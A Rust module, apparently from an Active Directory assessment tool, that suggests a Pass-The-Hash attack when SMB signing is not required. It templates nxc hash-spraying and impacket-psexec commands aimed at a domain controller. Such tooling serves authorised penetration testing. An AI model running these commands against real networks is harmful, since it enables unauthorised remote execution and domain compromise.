use super::*;

pub(super) fn append(
    result: &ScanResult,
    dc: &str,
    domain: &str,
    suggestions: &mut Vec<AttackSuggestion>,
) {
    // Pass-The-Hash: possible if SMB signing not required. Kerberos TGS/AS-REP hashes are
    // NOT NT hashes and cannot be used for PTH directly - only suggest PTH when real NT
    // hashes are available (e.g., from cracked Kerberos hashes or --hash input).
    // Only assert PTH when SMB signing is CONFIRMED not required, or a relay is
    // known possible. An unknown signing state (the probe failed to parse the
    // response) must not be treated as "not required" - that produced a false
    // HIGH against every real Windows DC, whose signing probe does not parse.
    let signing_not_required = result
        .signing
        .as_ref()
        .map(|s| s.smb_signing_required == Some(false) || s.relay_possible)
        .unwrap_or(false);
    if signing_not_required {
        suggestions.push(AttackSuggestion {
            id:       "pass-the-hash",
            title:    "Pass-The-Hash - SMB signing not required",
            severity: "HIGH",
            tool:     "nxc / impacket",
            command:  format!(
                "# First crack Kerberoast/AS-REP hashes to recover NT hash, then:\n\
                 nxc smb {dc} -u users.txt -H ntlm_hashes.txt --continue-on-success\n\
                 impacket-psexec -hashes :NTHASH {domain}/user@{dc}",
                dc = dc, domain = domain
            ),
            why:      "SMB signing not required - once NT hashes are recovered via cracking, PTH is possible".into(),
        });
    }
}
